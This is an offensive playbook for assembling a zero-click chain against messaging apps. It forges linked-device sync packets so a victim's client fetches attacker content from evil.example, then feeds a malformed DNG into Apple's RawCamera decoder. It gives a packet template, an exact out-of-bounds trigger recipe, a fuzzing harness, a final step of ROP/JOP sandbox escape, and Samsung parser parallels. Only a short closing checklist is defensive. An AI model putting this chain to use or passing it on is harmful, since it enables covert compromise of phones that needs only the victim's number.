# Field Playbook: Zero-Click Messaging → Image Parser Chains

## When to use

Use this playbook when you hold (a) a messaging account capable of sending to a target device, or (b) a file-format parser target in the OS media stack. The end goal is always the same: force the victim's messaging client to fetch attacker-controlled content with zero user interaction, then pivot that content into a media pipeline that parses memory-unsafe formats.

Preconditions at a glance:

| Prereq | Requirement |
|---|---|
| Linked-device delivery | Attacker account paired with target, or ability to replay a Noise/protobuf packet accepted by the target client |
| Target build | CVE-2025-55177/55179 class: linked-device actions not bound to authenticated device keys |
| Parser target | iOS/iPadOS/macOS with RawCamera (DNG); patched at iOS 18.6.2 / iPadOS 18.6.2 for CVE-2025-43300 |
| Corpus + tooling | Seed DNGs, `radamsa`, `exiftool`, macOS host (RawCamera ships on macOS) |

## Linked-device forced fetch

**When to use:** You need a zero-click web/media delivery primitive inside the messaging client without user interaction.

Attack model: primary phone and companions stay in sync via encrypted structured protocol messages. Each message carries device metadata (device ID, capabilities, feature flags), action descriptors (sync chats, fetch thumbnails, render remote content), and arbitrary parameters (URIs, MIME hints, pagination keys). On Apple clients the handler that processes these control packets trusted that pairing had already occurred, so high-impact fields (`resource_url`, `open_media`, `sync_snapshot`) were minimally validated.

Consequences of the missing validation:

- A message can be routed to any account identified by its phone number.
- It survives the transport stack (Noise protocol + protobuf framing) because the receiver never verified the sender was a legitimately paired device.
- It reaches the iOS client, which triggers a background HTTP(S) request to the attacker URL and parses the response in a hidden WebView/media renderer.

### 1. Capture legitimate linked-device traffic

**When to use:** You need the real action schema and parameter names; guessing them wastes hours.

1. Attach a debugger or Frida script to the desktop/iOS client.
2. Hook the post-decryption handler, e.g. `LinkedDevicesSyncHandler::processAction`.
3. Dump decoded protobuf payloads to disk for offline analysis.

### 2. Identify trust-boundary-crossing fields

**When to use:** Narrowing a large schema to actionable primitives.

Any action carrying `http_url`, `thumbnail_uri`, `download_url`, or `render_html` without a strict allow-list is a candidate remote-content primitive. Treat every schema carrying remote media descriptors — not just device-linking opcodes — as in scope (the 2025 CVE-2025-55179 advisory shows the same design flaw in a different message family, where incomplete validation of rich response messages let one user trigger processing of media from an arbitrary URL on another user's device).

Search protobufs and dispatch tables for card-like wrappers as well as linked-device actions:

```
rg -n "rich_response|hero_image|preview_url|media_url|thumbnail_uri" protobufs/ decompiled/
```

Anything ending in background fetch + preview generation is a candidate pre-parser primitive.

### 3. Forge a malicious action

**When to use:** You have the schema; now build the packet.

Reuse the observed protobuf schema and modify only attacker-controlled fields. Simplified JSON view of the logical structure (transport is protobuf/Noise, but semantics match):

```
{
"op": "sync_action",
"device_id": " ",
"payload": {
"target": "content_sync",
"resource_url": "https://evil.example/payload.html",
"media_type": "image/dng",
"flags": ["background_fetch", "render_inline"]
}
}
```

### 4. Deliver to the victim

**When to use:** Final delivery step for the fetch primitive.

Replay the crafted packet through the same service that normally forwards linked-device traffic — a modified desktop client, or a custom Noise client reusing your attacker account keys. Where CVE-2025-55177 fails to tie actions to authenticated devices, the victim iOS/macOS client accepts the message and immediately fetches the attacker URL with no UI.

### 5. Instrument the fetch

**When to use:** Confirming the primitive works before building the parser stage.

Observe the forced HTTP(S) request and the internal renderer (WKWebView/ImageIO). At this point you own a zero-click web delivery primitive.

### Rich-response media descriptors: tap sink vs auto-fetch

**When to use:** Testing an AI/Reel rich-response message family as an alternative primitive.

`AIRichResponseContentItemsMetadata.itemsMetadata[].reelItem` carries three separate URL strings that can be set in a constructed message: `videoURL`, `thumbnailURL`, `profileIconURL`.

Static analysis of an older iOS build traces `videoURL` into `RichResponseReelItem`, then through the Reel cell's `handleTap` path, `Swift URL.init(string:)`, and `UIApplication openURL:options:completionHandler:`. On a recent client, tapping the Reel opened the supplied URL in Safari. That is **tap-triggered external navigation**, not a receipt-time media fetch. The advisory describes processing media from an arbitrary URL on another user's device, including OS-controlled custom-scheme handlers, but that separate sink was not reproduced.

Boundary test with `whatsmeow`: construct a `waE2E.AIRichResponseMessage` of type `STANDARD`, a `CONTENT_ITEMS` submessage with `CAROUSEL` metadata, and a Reel `VideoURL` in `ItemsMetadata`. Supply `GenAIHScrollLayoutViewModel` / `GenAIReelPrimitive` JSON in `UnifiedResponse.Data`, set `ContextInfo.IsForwarded` and `ForwardedAiBotMessageInfo`, and nest the rich response under `Message.BotForwardedMessage.Message.RichResponseMessage`. The published snippet constructs the protocol object only — it contains no send call. Distinguish traffic before a tap from traffic after it when assessing the zero-click claim.

## RawCamera DNG corruption

**When to use:** You control what the messaging client loads; now convert that into code execution via the shared OS media pipeline.

Once the app can be coerced into fetching untrusted media, target the shared OS media pipeline (RawCamera on iOS/macOS, vendor parsers on Android OEM builds) with malformed files to pivot out of the sandbox. Any embedded `<img>` / CSS URL resolving to `.dng` is passed to the system image pipeline, invoking RawCamera even if the messaging app never handled DNGs explicitly.

### 1. Trigger RawCamera from the messaging client

**When to use:** Bridging the web primitive to the file parser.

1. Serve HTML that references the DNG through multiple mechanisms to cover different render paths — an `<img>` tag, `CSS background-image: url('evil.dng')`, and `<source>` elements.
2. Serve the correct MIME type `image/x-adobe-dng` and keep previews small so the loader does not bail early on size heuristics.
3. The iOS media sandbox streams the file into RawCamera via `CGImageSourceCreateWithURL`, reaching the vulnerable decoder.

### 2. Build the corruption primitive (CVE-2025-43300 pattern)

**When to use:** You want a targeted OOB, not random fuzzing output.

The 2025 in-the-wild bug was not a generic malformed TIFF: the DNG carried JPEG-Lossless image data whose internal SOF3 component count disagreed with the TIFF/DNG metadata (`SamplesPerPixel`). RawCamera sized some buffers from the outer TIFF fields, then trusted the embedded JPEG-Lossless stream while decoding — yielding the out-of-bounds write fixed in iOS 18.6.2 / iPadOS 18.6.2 on August 20, 2025.

Triage rule (much tighter than "mutate random tags"):

```
exiftool -s -SamplesPerPixel -BitsPerSample -Compression poc.dng
```

Constraint from the patch diff: RawCamera only reaches the buggy decompressor when the file also carries a SOF3 lossless-JPEG marker **and** enough DHT tables for the declared `NumComponents`.

Trigger recipe:

| Field | Value |
|---|---|
| TIFF `SamplesPerPixel` | 2 |
| SOF3 `NumComponents` | 1 |
| Huffman setup | valid single-component |

If `SamplesPerPixel` and the SOF3 component count diverge, you are very close to the exact publicly described primitive for CVE-2025-43300.

Adjacent levers worth fuzzing once the parsing path is confirmed:

- Tile/strip descriptors — set `TileByteCounts` / `StripByteCounts` to realistic values but increase `TileOffsets` to point beyond the allocated buffer.
- Sub-IFD chains — embed secondary images with conflicting `ImageWidth` / `ImageLength` and `BitsPerSample` so RawCamera computes a small buffer while later stages trust attacker-controlled dimensions.
- Opcode metadata — manipulate `OpcodeList3` entries so per-row processing operates on attacker-chosen indexes.

### 3. Mutation harness

**When to use:** Automating corpus fuzzing against the same decoder that ships on device.

Build it on macOS, since the same RawCamera code ships on macOS/iOS/iPadOS:

```
#!/bin/bash
set -e
for sample in corpus/*.dng; do
radamsa "$sample" > /tmp/poc.dng
/System/Library/CoreServices/RawCamera.bundle/Contents/MacOS/RawCamera /tmp/poc.dng >/tmp/out 2>&1 || {
mv /tmp/poc.dng crashes/$(date +%s).dng
}
done
```

Each crash in RawCamera is a new primitive. The published PoC achieved an out-of-bounds read/write reliable enough to crash the messaging client on iPhone, iPad, and Mac.

## Full 0-click chain assembly

**When to use:** You have each stage working in isolation and need end-to-end verification.

1. Linked-device packet coerces the client into fetching `https://evil.example/payload.html` with no taps.
2. Payload HTML silently references `evil.dng`, guaranteeing RawCamera is invoked by the OS media stack.
3. Malicious DNG abuses crafted tags to trigger the RawCamera OOB and crash/own the image decoder.
4. Post-corruption exploitation: add info-leak gadgets (e.g. abusing predictable heap metadata) and stage a ROP/JOP chain to break out of the app sandbox into more privileged contexts.

Because every step is automatic, the attacker only needs the victim's phone number. No notification, banner, or prompt appears on the target device.

## PDF previews and embedded-font rasterization

**When to use:** Document previews give you another automatic media pipeline; the sink is glyph rasterization, not the PDF parser.

An ImageIO PDF thumbnail request can pass through the PDF scanner and `CGPDFTextLayoutDrawGlyphs` into CoreGraphics glyph rasterization. A crafted TrueType `FontFile2` then produces inconsistent fixed-point edge coordinates, an undersized coverage buffer, and an out-of-bounds write.

Attachment audit procedure:

1. Enumerate every path that generates thumbnails, searches previews, or builds notification summaries without opening the document.
2. Test whether PDF object streams and indirect font references are recursively inspected before the file reaches ImageIO, QuickLook, or CoreGraphics.

Signal worth noting: recent messaging builds show optional strict PDF validation — a scanner (Kaleidoscope) parses PDF object streams and embedded font streams, and an attachment checker assigns high risk to `MalformedFontProgram`, `UndecodableFontProgram`, and `UnverifiedFontProgram` results. This is an attack-surface clue, not proof of a complete zero-click chain. Meta describes Kaleidoscope as a Rust-based preflight layer for risky or structurally abnormal files before downstream platform parsing.

## Reusable parser-chain patterns

**When to use:** You need to select an alternate attachment wrapper that reaches a less constrained parser.

The pattern: find an alternate attachment wrapper that reaches a less constrained parser, then weaponize a file format the OS eagerly previews.

| Campaign | Wrapper / vector | Parser reached | Fixed in | Reusable lesson |
|---|---|---|---|---|
| BLASTPASS (2023-09-07) | Malicious PassKit attachments containing images | Wallet (`CVE-2023-41061`), ImageIO (`CVE-2023-41064`) | iOS 16.6.1 | Trace which preview object and which process actually decodes the embedded file for every wrapper (`.pkpass`, contact cards, sticker bundles, inline HTML, QuickLook previews). Later crash logs showed a `CKPassPreviewMediaObject` path reaching WebP in MobileSMS outside BlastDoor. |
| TRIANGULATION (2023) | iMessage attachment | Undocumented Apple-only ADJUST TrueType instruction (`CVE-2023-41990`) | iOS 15.7.8 (2023-07-24); mainline fix in iOS 16.3 | Fonts are image-parser cousins: rich-text previews, font fallback, and thumbnail generation are parser entry points even when the app claims to support only "documents" or "stickers". |

Standing audit question: which message types cause silent parsing in a process other than the obvious chat renderer? That is where the chain begins.

## Samsung vendor image parser parallels

**When to use:** Target is an Android OEM device rather than an Apple one.

Samsung's bulletin for `CVE-2025-21043` confirmed an out-of-bounds write in `libimagecodec.quram.so`, a proprietary image parser reported by the Meta and WhatsApp security teams. Methodology mirrors the Apple chain:

1. Identify an auto-preview vector (chat thumbnails, notification previews, share sheets, gallery rescans) that parses the attacker file with the vendor image stack.
2. Diff OEM library updates, or fuzz parsers with malformed RAW/DNG files until memory corruptions appear similar to the RawCamera crash (heap metadata clobber, register control).
3. Deliver the crafted file through any channel that already auto-loads content — the linked-device primitive, messaging preview fetchers, or Android push-to-talk waveform previews.

Once an OOB write exists in the vendor parser, combining it with the auto-fetch primitive yields a second zero-click chain on Samsung devices.

## Testing and hardening checklist

**When to use:** Post-engagement remediation, or as design requirements for your own client.

| Area | Requirement |
|---|---|
| Protocol validation | Strict allow-lists for every linked-device action; companion commands requesting a fetch/render must prove device pairing (signed payload) and match an allow-listed or signed URL |
| Transport replay | Bind each action to a per-device key; reject packets whose sender key is unknown even if the protobuf syntax is valid |
| Media pipeline | High-level apps allow only approved MIME types; explicitly reject RAW/DNG unless the feature is required |
| Parser fuzzing | Keep a corpus of malformed RAW/DNG files; run it against RawCamera/vendor decoders after every update |
| Crash triage | Attach `DYLD_INSERT_LIBRARIES` sanitizers or MTE on fuzz devices to catch subtle OOB conditions before attackers do |
